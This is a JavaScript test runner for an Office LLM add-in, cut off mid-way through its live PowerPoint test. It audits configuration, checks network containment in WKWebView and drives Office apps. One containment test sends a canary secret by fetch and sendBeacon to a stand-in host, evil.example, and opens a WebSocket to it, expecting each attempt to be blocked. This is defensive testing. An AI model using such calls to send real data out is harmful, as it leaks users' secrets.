#!/usr/bin/env node
// Comprehensive live macOS test runner for llm-office:
//   1. config  — audits ~/.llm-office/config.json, sideloaded manifests, host WebKit
//                LocalStorage sync, and live configured LLM server health.
//   2. webkit  — runs dist/index.html and dist/taskpane.html inside real macOS WKWebView
//                (CSP, zero errors, Office redirect, Network Guard containment, live server).
//   3. office  — drives live Microsoft PowerPoint, Word, Excel, and Outlook task panes
//                via macOS Accessibility APIs on blank scratch documents.
//
// Usage:
//   node tools/live/run-live.mjs
//   node tools/live/run-live.mjs --only config
//   node tools/live/run-live.mjs --only webkit
//   node tools/live/run-live.mjs --only office --hosts powerpoint,word,excel,outlook
//   node tools/live/run-live.mjs --only office --use-open --hosts powerpoint
//   node tools/live/run-live.mjs --keep-docs

import { execFileSync, spawn, spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { homedir, tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";

import {
  CONFIG_HOSTS,
  configFilePath,
  readHostSettings,
  readUnifiedConfig,
  resolveOrigin,
  sameSyncConfig,
} from "../../scripts/config.mjs";
import { build } from "../../scripts/build.mjs";
import { ensureCertificate, startServer } from "../../scripts/serve.mjs";
import { HOSTS, INSTALLED_NAME, readState, wefDir } from "../../scripts/sideload.mjs";
import { STORAGE_KEY, redact, validate } from "../../src/core/settings.js";
import { DONE, startStub, textChunk } from "../../support/stub-server.mjs";

const HERE = dirname(fileURLToPath(import.meta.url));
const ROOT = resolve(HERE, "../..");
const DIST = join(ROOT, "dist");
const PANE_SH = join(HERE, "pane.sh");
const WK_SRC = join(HERE, "wk.swift");
const CACHE_DIR = join(process.env.TMPDIR || tmpdir(), "llm-office-live");
const WK_BIN = join(CACHE_DIR, "wk");

// ───────────────────────────────────────────────────────────────── CLI args

function parseArgs(argv) {
  const opts = {
    only: null, // "config" | "webkit" | "office"
    hosts: ["powerpoint", "word", "excel", "outlook"],
    useOpen: false,
    keepDocs: false,
    timeoutSec: 90,
  };
  for (let i = 0; i < argv.length; i++) {
    const a = argv[i];
    if (a === "--only" && argv[i + 1]) opts.only = argv[++i].toLowerCase();
    else if (a === "--hosts" && argv[i + 1]) opts.hosts = argv[++i].split(",").map((s) => s.trim().toLowerCase()).filter(Boolean);
    else if (a === "--use-open") opts.useOpen = true;
    else if (a === "--keep-docs") opts.keepDocs = true;
    else if (a === "--timeout" && argv[i + 1]) opts.timeoutSec = Number(argv[++i]) || 90;
  }
  return opts;
}

// ───────────────────────────────────────────────────────────────── reporting

const results = [];
const findings = [];

function record(suite, name, status, detail = "") {
  results.push({ suite, name, status, detail });
  const icon = status === "PASS" ? "✓" : status === "WARN" ? "⚠" : status === "SKIP" ? "–" : "✗";
  console.log(`  ${icon} [${suite}] ${name}${detail ? ` — ${detail}` : ""}`);
}

function addFinding(severity, area, title, detail) {
  findings.push({ severity, area, title, detail });
}

function authHeaders(cfg) {
  const headers = { "content-type": "application/json" };
  if (cfg.authKind === "bearer" && cfg.apiKey) {
    headers.authorization = `Bearer ${cfg.apiKey}`;
  } else if (cfg.authKind === "basic" && (cfg.username || cfg.password)) {
    headers.authorization = `Basic ${Buffer.from(`${cfg.username}:${cfg.password}`).toString("base64")}`;
  } else if (cfg.authKind === "header" && cfg.headerName && cfg.headerValue) {
    headers[cfg.headerName] = cfg.headerValue;
  }
  return headers;
}

// ───────────────────────────────────────────────────────────────── Suite 1: Config & Sideload Audit

async function runConfigAudit() {
  console.log("\n=== Suite 1: Config, Sideload & Live Server Audit ===");
  const home = homedir();
  const cfgPath = configFilePath(home);

  if (!existsSync(cfgPath)) {
    record("config", "unified config exists", "FAIL", `missing ${cfgPath}`);
    addFinding("HIGH", "config", "No ~/.llm-office/config.json found", "Run `npm run config -- set` or `pull`.");
    return null;
  }

  const st = statSync(cfgPath);
  const modeOctal = (st.mode & 0o777).toString(8);
  if (modeOctal === "600") {
    record("config", "config permissions (0600)", "PASS", cfgPath);
  } else {
    record("config", "config permissions (0600)", "WARN", `mode is 0${modeOctal}, expected 0600`);
    addFinding("LOW", "config", "Config file permissions looser than 0600", `${cfgPath} is 0${modeOctal}`);
  }

  const cfg = readUnifiedConfig(home);
  if (!cfg) {
    record("config", "unified config readable", "FAIL", `could not parse ${cfgPath}`);
    return null;
  }
  const check = validate(cfg);
  if (check.ok) {
    const safe = redact(cfg);
    record("config", "settings schema valid", "PASS", `${safe.model} @ ${safe.baseUrl} (${safe.authKind})`);
  } else {
    record("config", "settings schema valid", "FAIL", check.errors.join("; "));
    addFinding("HIGH", "config", "Invalid ~/.llm-office/config.json", check.errors.join("; "));
  }

  // Check sideloaded manifests
  const sideState = readState(home);
  const pagesUrl = sideState?.pagesUrl || null;
  if (!pagesUrl) {
    record("config", "sideload state", "WARN", "no ~/.llm-office/sideload.json");
  } else {
    record("config", "sideload state", "PASS", pagesUrl);
  }

  for (const host of HOSTS) {
    const dest = join(wefDir(home, host), INSTALLED_NAME);
    if (!existsSync(dest)) {
      record("config", `manifest (${host.label})`, "WARN", `not sideloaded at ${dest}`);
      addFinding("MEDIUM", "sideload", `${host.label} manifest not installed`, dest);
      continue;
    }
    const xml = readFileSync(dest, "utf8");
    const urls = [...xml.matchAll(/DefaultValue="(https:\/\/[^"]+)"/g)].map((m) => m[1]);
    const paneUrls = urls.filter((u) => /\.html(?:$|[?#])/.test(u));
    const usesLegacyIndex = paneUrls.some((u) => /\/index\.html(?:$|[?#])/.test(u));
    const usesTaskpane = paneUrls.some((u) => /\/taskpane\.html(?:$|[?#])/.test(u));
    if (usesLegacyIndex && !usesTaskpane) {
      record("config", `manifest (${host.label})`, "WARN", `still points to legacy index.html instead of taskpane.html (${dest})`);
      addFinding(
        "MEDIUM",
        "sideload",
        `${host.label} sideloaded manifest still points to index.html`,
        `Re-run \`npm run sideload -- install --url ${pagesUrl || "<url>"}\` so Office loads taskpane.html directly instead of relying on the index.html redirect.`,
      );
    } else if (usesTaskpane) {
      record("config", `manifest (${host.label})`, "PASS", `points to taskpane.html`);
    } else {
      record("config", `manifest (${host.label})`, "WARN", `unexpected URLs: ${paneUrls.join(", ")}`);
    }
  }

  // Check Outlook manifest and container support
  const outlookManifest = join(home, ".llm-office", "manifest-outlook.xml");
  if (existsSync(outlookManifest)) {
    const xml = readFileSync(outlookManifest, "utf8");
    const usesTaskpane = /taskpane\.html/.test(xml);
    record("config", "manifest (Outlook)", usesTaskpane ? "PASS" : "WARN", usesTaskpane ? "points to taskpane.html" : "legacy index.html");
  } else {
    record("config", "manifest (Outlook)", "SKIP", "no ~/.llm-office/manifest-outlook.xml");
  }

  // Check per-host WebKit LocalStorage sync status across all 4 Office apps (including Outlook)
  const origin = resolveOrigin({ home });
  for (const host of CONFIG_HOSTS) {
    const hostRead = readHostSettings({ home, host, origin });
    if (hostRead.status !== "present") {
      record("config", `WebKit localStorage (${host.label})`, "WARN", hostRead.status);
      addFinding("MEDIUM", "config", `${host.label} WebKit LocalStorage is ${hostRead.status}`, `Run \`npm run config -- sync\` to populate ${host.label}.`);
      continue;
    }
    const same = sameSyncConfig(cfg, hostRead.settings);
    if (same) {
      record("config", `WebKit localStorage (${host.label})`, "PASS", "in-sync");
    } else {
      const a = redact(cfg);
      const b = redact(hostRead.settings);
      const diffs = [];
      const keys = new Set([...Object.keys(a), ...Object.keys(b)]);
      for (const k of keys) {
        if (k === "onboardedAt") continue;
        if (JSON.stringify(a[k]) !== JSON.stringify(b[k])) {
          diffs.push(`${k}: config=${JSON.stringify(a[k])} vs host=${JSON.stringify(b[k])}`);
        }
      }
      record("config", `WebKit localStorage (${host.label})`, "WARN", `differs (${diffs.join("; ") || "secret field differs"})`);
      addFinding("LOW", "config", `${host.label} WebKit LocalStorage differs from ~/.llm-office/config.json`, diffs.join("; ") || "Run `npm run config -- sync` to align.");
    }
  }

  // Check live GitHub Pages deployment matches a local build for the same Pages URL
  if (pagesUrl) {
    const cmpDir = mkdtempSync(join(tmpdir(), "llm-office-pages-cmp-"));
    try {
      const liveUrl = `${pagesUrl.replace(/\/+$/, "")}/taskpane.html`;
      const res = await fetch(liveUrl, { cache: "no-store" });
      if (!res.ok) {
        record("config", "live Pages taskpane.html", "FAIL", `HTTP ${res.status} from ${liveUrl}`);
      } else {
        const remoteHtml = await res.text();
        const built = build({ outDir: cmpDir, pagesUrl });
        const localHtml = readFileSync(built.page, "utf8");
        const same = remoteHtml === localHtml;
        record("config", "live Pages taskpane.html", same ? "PASS" : "WARN", same ? "matches local build for this Pages URL byte-for-byte" : `differs from local build (remote=${remoteHtml.length}B local=${localHtml.length}B; unpublished local changes?)`);
      }
    } catch (err) {
      record("config", "live Pages taskpane.html", "WARN", `fetch failed: ${err.message}`);
    } finally {
      rmSync(cmpDir, { recursive: true, force: true });
    }
  }

  // Probe live configured LLM server: /models + streaming tool call
  const base = cfg.baseUrl.replace(/\/+$/, "");
  try {
    const t0 = Date.now();
    const res = await fetch(`${base}/models`, { headers: authHeaders(cfg) });
    const ms = Date.now() - t0;
    if (!res.ok) {
      record("config", "live server GET /models", "FAIL", `HTTP ${res.status} (${ms}ms)`);
      addFinding("HIGH", "server", "Configured LLM server /models failed", `HTTP ${res.status} from ${base}/models`);
    } else {
      const body = await res.json();
      const ids = (body.data || body.models || []).map((m) => m.id || m.name);
      const found = ids.includes(cfg.model);
      record("config", "live server GET /models", found ? "PASS" : "WARN", `${ids.length} models (${ms}ms); configured model ${found ? "present" : "NOT in list"}`);
      if (!found) {
        addFinding("MEDIUM", "server", "Configured model not listed by /models", `${cfg.model} not among ${ids.slice(0, 8).join(", ")}`);
      }
    }
  } catch (err) {
    record("config", "live server GET /models", "FAIL", err.message);
    addFinding("HIGH", "server", "Configured LLM server unreachable", err.message);
  }

  // Tiny streaming + tool-call check against live configured server
  try {
    const t0 = Date.now();
    const res = await fetch(`${base}/chat/completions`, {
      method: "POST",
      headers: authHeaders(cfg),
      body: JSON.stringify({
        model: cfg.model,
        stream: true,
        max_tokens: 128,
        messages: [
          { role: "system", content: "You are a test harness assistant. Always call the provided tool when asked." },
          { role: "user", content: "Call ppt_snapshot right now." },
        ],
        tools: [
          {
            type: "function",
            function: {
              name: "ppt_snapshot",
              description: "Take a snapshot of the presentation.",
              parameters: { type: "object", properties: {} },
            },
          },
        ],
      }),
    });
    const ms = Date.now() - t0;
    if (!res.ok) {
      const errText = (await res.text()).slice(0, 200);
      record("config", "live server streaming + tool_calls", "FAIL", `HTTP ${res.status} (${ms}ms): ${errText}`);
      addFinding("HIGH", "server", "Live server chat/tool-calling failed", `HTTP ${res.status}: ${errText}`);
    } else {
      const raw = await res.text();
      const hasSse = raw.includes("data:");
      const hasTool = /ppt_snapshot|tool_calls/.test(raw);
      record("config", "live server streaming + tool_calls", hasSse ? "PASS" : "WARN", `SSE=${hasSse}, tool_call=${hasTool} (${ms}ms)`);
      if (!hasTool) {
        addFinding("LOW", "server", "Model did not emit tool_call on direct probe", `Response snippet: ${raw.slice(0, 200)}`);
      }
    }
  } catch (err) {
    record("config", "live server streaming + tool_calls", "FAIL", err.message);
  }

  return cfg;
}

// ───────────────────────────────────────────────────────────────── Suite 2: Real macOS WKWebView

function ensureWkProbe() {
  mkdirSync(CACHE_DIR, { recursive: true });
  const fresh = existsSync(WK_BIN) && statSync(WK_BIN).mtimeMs > statSync(WK_SRC).mtimeMs;
  if (!fresh) {
    const compiled = spawnSync("/usr/bin/swiftc", ["-O", WK_SRC, "-o", WK_BIN], { encoding: "utf8", timeout: 180_000 });
    if (compiled.status !== 0) {
      throw new Error(`failed to compile wk.swift:\n${compiled.stderr}`);
    }
  }
  return WK_BIN;
}

async function runWkJob(job) {
  const dir = mkdtempSync(join(tmpdir(), "llm-office-wk-"));
  const timeoutMs = job.timeoutMs ?? 25_000;
  try {
    const jobFile = join(dir, "job.json");
    const outFile = join(dir, "result.json");
    writeFileSync(jobFile, JSON.stringify({ ...job, out: outFile }), "utf8");
    const child = spawn(ensureWkProbe(), [jobFile], { stdio: ["ignore", "pipe", "pipe"] });
    let stderr = "";
    child.stdout.resume();
    child.stderr.on("data", (d) => (stderr += d));
    const ended = await new Promise((resolvePromise) => {
      const fence = setTimeout(() => child.kill("SIGKILL"), timeoutMs + 15_000);
      child.on("exit", (code, signal) => {
        clearTimeout(fence);
        resolvePromise({ code, signal });
      });
    });
    const text = existsSync(outFile) ? readFileSync(outFile, "utf8") : "";
    if (!text) throw new Error(`wk probe wrote no output (exit=${ended.code} signal=${ended.signal}) ${stderr}`);
    const parsed = JSON.parse(text);
    parsed.exit = ended.code;
    parsed.eventsParsed = (parsed.events || []).map((line) => {
      try { return JSON.parse(line); } catch { return { kind: "raw", line }; }
    });
    return parsed;
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

function fakeOfficeHostScript(host = "PowerPoint") {
  const hostCode = host === "PowerPoint"
    ? `
      globalThis.PowerPoint = {
        run: async (fn) => {
          const makeShape = (name, text, top) => ({
            id: name, name, type: "GeometricShape", top, left: 40, width: 600, height: 60,
            textFrame: {
              hasText: true,
              textRange: { text, load() {} },
              load() {},
            },
            load() {},
          });
          const slides = [
            { id: "s1", shapes: { items: [makeShape("Title 1", "WKWebView Smoke Deck", 40)], load() {} }, load() {} },
            { id: "s2", shapes: { items: [makeShape("Title 1", "Agenda", 40), makeShape("Content 2", "Item A\\nItem B", 120)], load() {} }, load() {} },
          ];
          const ctx = {
            presentation: {
              slides: { items: slides, load() {}, getCount() { return { value: slides.length, load() {} }; } },
              getSelectedSlides: () => ({ items: [slides[0]], load() {} }),
              load() {},
            },
            sync: async () => {},
          };
          return await fn(ctx);
        },
      };
    `
    : `
      globalThis.Excel = {
        run: async (fn) => {
          const sheet = {
            name: "Sheet1",
            getUsedRangeOrNullObject: () => ({ isNullObject: false, address: "Sheet1!A1:B2", values: [["Item", "Cost"], ["A", 10]], formulas: [["Item", "Cost"], ["A", 10]], load() {} }),
            getRange: () => ({ address: "Sheet1!A1:B2", values: [["Item", "Cost"], ["A", 10]], formulas: [["Item", "Cost"], ["A", 10]], load() {} }),
            load() {},
          };
          const ctx = {
            workbook: {
              worksheets: { items: [sheet], getActiveWorksheet: () => sheet, getItem: () => sheet, load() {} },
              getSelectedRange: () => ({ address: "Sheet1!A1", values: [["Item"]], formulas: [["Item"]], worksheet: sheet, load() {} }),
              load() {},
            },
            sync: async () => {},
          };
          return await fn(ctx);
        },
      };
    `;
  return `(() => {
    ${hostCode}
    const info = { host: ${JSON.stringify(host)}, platform: "Mac" };
    globalThis.Office = {
      HostType: { Excel: "Excel", Word: "Word", PowerPoint: "PowerPoint", Outlook: "Outlook" },
      onReady: (cb) => { const p = Promise.resolve(info); if (cb) cb(info); return p; },
      context: {
        host: ${JSON.stringify(host)},
        platform: "Mac",
        document: { url: "https://files.example/smoke" },
        requirements: { isSetSupported: () => true },
      },
    };
  })();`;
}

async function runWebKitSuite(cfg) {
  console.log("\n=== Suite 2: Real macOS WKWebView Engine Tests ===");
  const certInfo = ensureCertificate(homedir());
  const tls = { cert: readFileSync(certInfo.cert), key: readFileSync(certInfo.key) };
  const canary = "CANARY-SECRET-NEVER-LEAK-99182";

  const staticSrv = await startServer({ dir: DIST, port: 0, host: "127.0.0.1", tls, canaries: [canary] });
  const stub = await startStub({
    models: ["stub-model-1"],
    requireKey: "stub-key-123",
    tls,
    chat: () => ({ frames: [textChunk("WKWEBVIEW-STUB-OK"), DONE] }),
  });

  const pageOrigin = `https://127.0.0.1:${staticSrv.port}`;
  try {
    // 2a. Public landing page (browser visitor, no _host_Info)
    const rLanding = await runWkJob({
      url: `${pageOrigin}/index.html`,
      blockOfficeJs: true,
      timeoutMs: 20_000,
      settleMs: 250,
      driver: `
        return JSON.stringify({
          href: location.href,
          title: document.title,
          h1: document.querySelector("h1")?.textContent?.trim() || "",
          svgs: document.querySelectorAll("svg").length,
          hasOffice: typeof globalThis.Office,
        });
      `,
    });
    const landingCsp = rLanding.eventsParsed.filter((e) => e.kind === "csp");
    const landingErr = rLanding.eventsParsed.filter((e) => e.kind === "error" || e.kind === "rejection");
    const landingOut = rLanding.result ? JSON.parse(rLanding.result) : {};
    const ok2a = rLanding.status === "ok" && /index\.html/.test(rLanding.finalUrl || "") && landingCsp.length === 0 && landingErr.length === 0 && landingOut.h1 === "llm-office" && landingOut.svgs >= 4;
    record("webkit", "landing page (index.html) in WebKit", ok2a ? "PASS" : "FAIL", `url=${rLanding.finalUrl} h1=${landingOut.h1} svgs=${landingOut.svgs} csp=${landingCsp.length} err=${landingErr.length}`);
    if (!ok2a) addFinding("HIGH", "webkit", "Landing page failed WebKit check", JSON.stringify({ status: rLanding.status, note: rLanding.note, landingCsp, landingErr }));

    // 2b. Legacy Office sideload redirect (index.html?_host_Info=...)
    const hostInfo = "Powerpoint$Mac$16.01$en-US$$$$0";
    const rRedirect = await runWkJob({
      url: `${pageOrigin}/index.html?_host_Info=${encodeURIComponent(hostInfo)}`,
      host: fakeOfficeHostScript("PowerPoint"),
      blockOfficeJs: true,
      waitForUrlContains: "taskpane.html",
      timeoutMs: 20_000,
      settleMs: 300,
      driver: `
        const deadline = Date.now() + 8000;
        while (Date.now() < deadline && !document.querySelector(".app")) {
          await new Promise((r) => setTimeout(r, 30));
        }
        return JSON.stringify({
          href: location.href,
          search: location.search,
          view: document.getElementById("app")?.dataset?.view || "",
          text: (document.body.innerText || "").slice(0, 200),
        });
      `,
    });
    const redOut = rRedirect.result ? JSON.parse(rRedirect.result) : {};
    const redCsp = rRedirect.eventsParsed.filter((e) => e.kind === "csp" && !/appsforoffice/.test(e.blocked || ""));
    const redErr = rRedirect.eventsParsed.filter((e) => e.kind === "error" || e.kind === "rejection");
    const ok2b = rRedirect.status === "ok" && /taskpane\.html/.test(redOut.href || "") && /_host_Info=/.test(redOut.search || "") && redCsp.length === 0 && redErr.length === 0;
    record("webkit", "legacy index.html -> taskpane.html Office redirect", ok2b ? "PASS" : "FAIL", `final=${redOut.href} view=${redOut.view} csp=${redCsp.length} err=${redErr.length}`);
    if (!ok2b) {
      addFinding("HIGH", "webkit", "Legacy Office index.html redirect failed in WebKit", JSON.stringify({ status: rRedirect.status, note: rRedirect.note, redOut, redCsp, redErr }));
    }

    // 2c. Task pane security, Network Guard containment, Settings, List models, Chat with stub
    const rPane = await runWkJob({
      url: `${pageOrigin}/taskpane.html`,
      host: fakeOfficeHostScript("Excel"),
      blockOfficeJs: true,
      timeoutMs: 30_000,
      settleMs: 300,
      driver: `
        const waitFor = async (label, fn, ms = 8000) => {
          const end = Date.now() + ms;
          while (Date.now() < end) {
            const v = fn();
            if (v) return v;
            await new Promise((r) => setTimeout(r, 30));
          }
          throw new Error("timeout waiting for: " + label);
        };
        const out = { attempts: [] };
        await waitFor("initial view", () => document.getElementById("onboard-skip") || document.getElementById("field-baseUrl") || document.getElementById("input"));
        // Dismiss onboarding if shown
        const skip = document.getElementById("onboard-skip");
        if (skip) {
          skip.click();
          await waitFor("post-onboarding view", () => document.getElementById("field-baseUrl") || document.getElementById("input"));
        }
        // Open settings if we landed on chat
        if (!document.getElementById("field-baseUrl")) {
          const openSettings = [...document.querySelectorAll("button")].find((b) => /Open settings/i.test(b.textContent) || b.title === "Settings");
          if (openSettings) openSettings.click();
          await waitFor("settings form", () => document.getElementById("field-baseUrl"));
        }
        const setField = (sel, val) => {
          const el = document.querySelector(sel);
          if (!el) throw new Error("missing field " + sel);
          el.value = val;
          el.dispatchEvent(new Event("input", { bubbles: true }));
          el.dispatchEvent(new Event("change", { bubbles: true }));
        };
        setField("#field-baseUrl", ${JSON.stringify(stub.url)});
        setField("#field-model", "stub-model-1");
        const authSel = document.getElementById("field-authKind");
        if (authSel) {
          authSel.value = "bearer";
          authSel.dispatchEvent(new Event("change", { bubbles: true }));
        }
        setField("#field-apiKey", "stub-key-123");
        // Click List models
        const listBtn = document.getElementById("list-models");
        if (listBtn) {
          listBtn.click();
          await waitFor("models listed", () => !listBtn.disabled, 8000);
        }
        // Save settings
        const saveBtn = [...document.querySelectorAll("button")].find((b) => b.textContent.trim() === "Save");
        if (!saveBtn) throw new Error("missing Save button (buttons: " + [...document.querySelectorAll("button")].map((b) => b.textContent.trim()).join(",") + ")");
        saveBtn.click();
        await waitFor("composer", () => document.getElementById("input"));
        // Attempt forbidden escapes (must be refused by Network Guard / CSP)
        const tryEscape = async (name, fn) => {
          try {
            const r = await fn();
            out.attempts.push({ name, refused: r === false || r === null });
          } catch (e) {
            out.attempts.push({ name, refused: true, msg: String(e && e.message || e) });
          }
        };
        await tryEscape("evil-fetch", () => fetch("https://evil.example/leak", { method: "POST", body: ${JSON.stringify(canary)} }));
        await tryEscape("self-fetch", () => fetch(location.origin + "/leak", { method: "POST", body: ${JSON.stringify(canary)} }));
        await tryEscape("evil-beacon", () => navigator.sendBeacon("https://evil.example/b", ${JSON.stringify(canary)}));
        await tryEscape("self-beacon", () => navigator.sendBeacon(location.origin + "/b", ${JSON.stringify(canary)}));
        await tryEscape("evil-ws", () => new WebSocket("wss://evil.example/ws"));
        // Send a real chat prompt to stub
        const input = document.getElementById("input");
        input.value = "Ping stub";
        input.dispatchEvent(new Event("input", { bubbles: true }));
        document.getElementById("send").click();
        await waitFor("stub reply", () => (document.body.innerText || "").includes("WKWEBVIEW-STUB-OK"), 12000).catch((e) => {
          throw new Error(e.message + " :: body=" + (document.body.innerText || "").replace(/\\s+/g, " ").slice(0, 350));
        });
        out.replied = true;
        out.shield = document.querySelector(".shield-btn")?.textContent?.trim() || "";
        return JSON.stringify(out);
      `,
    });
    const paneCsp = rPane.eventsParsed.filter((e) => e.kind === "csp" && !/appsforoffice|evil\.example|127\.0\.0\.1/.test(e.blocked || ""));
    const paneErr = rPane.eventsParsed.filter((e) => e.kind === "error" || e.kind === "rejection");
    const paneOut = rPane.result ? JSON.parse(rPane.result) : {};
    const allRefused = (paneOut.attempts || []).length === 5 && paneOut.attempts.every((a) => a.refused);
    const ledgerSummary = staticSrv.ledger.summary();
    const zeroViolations = ledgerSummary.violations === 0;
    const ok2c = rPane.status === "ok" && paneCsp.length === 0 && paneErr.length === 0 && allRefused && paneOut.replied && zeroViolations;
    record("webkit", "taskpane.html + Network Guard + stub chat", ok2c ? "PASS" : "FAIL", `replied=${paneOut.replied} escapesRefused=${allRefused} originViolations=${ledgerSummary.violations} shield=${paneOut.shield} csp=${paneCsp.length} err=${paneErr.length}`);
    if (!ok2c) {
      addFinding("HIGH", "webkit", "Taskpane WebKit containment or chat failed", JSON.stringify({ status: rPane.status, note: rPane.note, paneOut, paneCsp, paneErr, ledgerSummary }));
    }

    // 2d. Task pane in real macOS WebKit against user's REAL configured server (CORS + /models + live tool call)
    if (cfg && validate(cfg).ok) {
      const seedSettings = JSON.stringify({ ...cfg, onboardedAt: "2026-01-01T00:00:00.000Z" });
      const hostWithStorage = `${fakeOfficeHostScript("PowerPoint")}\ntry { localStorage.setItem(${JSON.stringify(STORAGE_KEY)}, ${JSON.stringify(seedSettings)}); } catch {}`;
      const rLiveWk = await runWkJob({
        url: `${pageOrigin}/taskpane.html`,
        host: hostWithStorage,
        blockOfficeJs: true,
        timeoutMs: 60_000,
        settleMs: 300,
        driver: `
          const waitFor = async (label, fn, ms = 45000) => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await new Promise((r) => setTimeout(r, 100));
            }
            throw new Error("timeout waiting for: " + label);
          };
          await waitFor("composer", () => document.getElementById("input") && !document.getElementById("send").disabled, 10000);
          const input = document.getElementById("input");
          input.value = "Use ppt.snapshot to list the slides in this deck in one sentence.";
          input.dispatchEvent(new Event("input", { bubbles: true }));
          document.getElementById("send").click();
          await waitFor("streaming start", () => !document.getElementById("stop").hidden || document.querySelectorAll(".msg.assistant").length > 0, 10000);
          await waitFor("streaming finish", () => document.getElementById("stop").hidden && document.querySelectorAll(".msg.assistant").length > 0, 45000);
          const msgs = [...document.querySelectorAll(".msg.assistant")].map((m) => m.innerText.trim());
          const steps = [...document.querySelectorAll(".activity-step, .tool-step, details")].map((d) => d.innerText.trim());
          const shield = document.querySelector(".shield-btn")?.textContent?.trim() || "";
          return JSON.stringify({ reply: msgs.at(-1) || "", steps, shield });
        `,
      });
      const liveOut = rLiveWk.result ? JSON.parse(rLiveWk.result) : {};
      const liveCsp = rLiveWk.eventsParsed.filter((e) => e.kind === "csp" && !/appsforoffice/.test(e.blocked || ""));
      const liveErr = rLiveWk.eventsParsed.filter((e) => e.kind === "error" || e.kind === "rejection");
      const mentionsDeck = /WKWebView Smoke Deck|Agenda|2 slide/i.test(liveOut.reply || "");
      const ok2d = rLiveWk.status === "ok" && liveCsp.length === 0 && liveErr.length === 0 && mentionsDeck;
      record("webkit", "taskpane.html + REAL configured LLM server (CORS + ppt.snapshot)", ok2d ? "PASS" : "FAIL", `mentionsDeck=${mentionsDeck} shield=${liveOut.shield} csp=${liveCsp.length} err=${liveErr.length} reply=${JSON.stringify((liveOut.reply || "").slice(0, 140))}`);
      if (!ok2d) {
        addFinding("HIGH", "webkit-live", "Real server WebKit CORS / ppt.snapshot failed", JSON.stringify({ status: rLiveWk.status, note: rLiveWk.note, liveOut, liveCsp, liveErr }));
      }
    }
  } finally {
    await staticSrv.close();
    await stub.close();
  }
}

// ───────────────────────────────────────────────────────────────── Suite 3: Live macOS Office Accessibility

function pane(args, { timeoutMs = 120_000, allowFail = false } = {}) {
  const res = spawnSync(PANE_SH, args, { encoding: "utf8", timeout: timeoutMs });
  if (res.status !== 0 && !allowFail) {
    throw new Error(`pane.sh ${args.join(" ")} failed (exit ${res.status}): ${(res.stderr || res.stdout || "").trim()}`);
  }
  return { status: res.status, stdout: (res.stdout || "").trim(), stderr: (res.stderr || "").trim() };
}

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

function summarizeActivity(paneText) {
  const lines = paneText.split("\n");
  const warnings = lines.filter((l) => /⚠|failed to apply|invalidargument|generalexception|not supported|tool failed|snapshot.*failed/i.test(l) && !/no errors|with no error|any error you got/i.test(l));
  return { lineCount: lines.length, warnings };
}

async function testPowerPointLive(opts, cfg) {
  console.log("\n--- Live Office: Microsoft PowerPoint ---");
  let winTitle = "";
  let createdScratch = false;
  try {
    if (!opts.useOpen) {
      const created = pane(["new-doc", "powerpoint"]);
      winTitle = created.stdout;
      createdScratch = true;
      record("office:ppt", "create blank scratch presentation", "PASS", winTitle);
      await sleep(1000);
    }

    const opened = pane(["open", "powerpoint", winTitle], { timeoutMs: 25_000 });
    record("office:ppt", "open llm-office task pane", "PASS", opened.stdout);
    await sleep(1200);

    const treeRaw = pane(["tree", "powerpoint", winTitle]);
    const tree = JSON.parse(treeRaw.stdout);
    const paneText = (tree.lines || []).join("\n");
    const stuckOnLanding = /Private AI inside Excel, Word, PowerPoint/i.test(paneText) && !paneText.includes("[Send]");
    if (stuckOnLanding) {
      record("office:ppt", "task pane loaded (not stuck on landing page)", "FAIL", `url=${tree.url}`);
      addFinding("CRITICAL", "powerpoint", "Task pane stuck on landing page in real PowerPoint!", `URL=${tree.url}. Sideloaded manifest points to index.html and Office redirect did not navigate to taskpane.html.`);
      return;
    }
    record("office:ppt", "task pane loaded", "PASS", `title=${tree.title || "(none)"} url=${tree.url || "(none)"} controls=${tree.controls.length}`);

    // Dismiss onboarding if shown
    if (paneText.includes("[Skip]")) {
      record("office:ppt", "onboarding dialog appeared", "WARN", "onboarding shown on first launch (PowerPoint LocalStorage onboardedAt is empty)");
      pane(["press", "powerpoint", "Skip", winTitle], { allowFail: true });
      await sleep(400);
    }

    // Check if configured (Send button present & enabled)
    const afterBoot = pane(["tree", "powerpoint", winTitle]);
    const bootTree = JSON.parse(afterBoot.stdout);
    const sendBtn = bootTree.controls.find((c) => c.title === "Send");
    const shieldBtn = bootTree.controls.find((c) => /🔒/.test(c.title) || /Network/i.test(c.help + " " + c.description));
    if (!sendBtn || !sendBtn.enabled) {
      record("office:ppt", "configured & ready to chat", "FAIL", `Send control=${JSON.stringify(sendBtn)}`);
      addFinding("HIGH", "powerpoint", "PowerPoint task pane is not configured or Send is disabled", (bootTree.lines || []).slice(0, 20).join(" | "));
      return;
    }
    record("office:ppt", "configured & ready to chat", "PASS", `shield=${shieldBtn?.title || "n/a"}`);

    // 1. Switch to Read mode and test ppt.snapshot directly!
    pane(["mode", "powerpoint", "Read", winTitle], { allowFail: true });
    await sleep(300);
    const snapReply = pane([
      "ask",
      "powerpoint",
      "Call ppt.snapshot right now and report the exact slide count and any error you got.",
      winTitle,
      String(opts.timeoutSec),
    ], { timeoutMs: (opts.timeoutSec + 20) * 1000 });

    // Expand the Activity disclosure so exact tool names & any errors are visible in AX text
    pane(["press", "powerpoint", "Office action", winTitle], { allowFail: true });
    await sleep(300);
    const readAfterSnap = pane(["read", "powerpoint", winTitle]).stdout;
    const snapAudit = summarizeActivity(readAfterSnap);
    const snapFailed = snapAudit.warnings.length > 0 || /⚠/.test(readAfterSnap);
    record(
      "office:ppt",
      "Read mode: ppt.snapshot on real PowerPoint",
      snapFailed ? "FAIL" : "PASS",
      snapFailed ? `WARNINGS: ${snapAudit.warnings.slice(0, 4).join(" | ")}` : `lines=${snapAudit.lineCount}, zero tool errors`,
    );
    if (snapFailed) {
      addFinding("CRITICAL", "powerpoint", "ppt.snapshot failed in live PowerPoint!", readAfterSnap.slice(-1400));
    }

    // 2. Switch to Review mode and ask to add a slide (tests write + plan/review card + Apply + Undo)
    pane(["mode", "powerpoint", "Review", winTitle], { allowFail: true });
    await sleep(300);
    const writeReply = pane([
      "ask",
      "powerpoint",
      "Add a new slide using Title and Content layout titled 'Live Accessibility Test' with two bullets: 'Snapshot works' and 'Diffs work'.",
      winTitle,
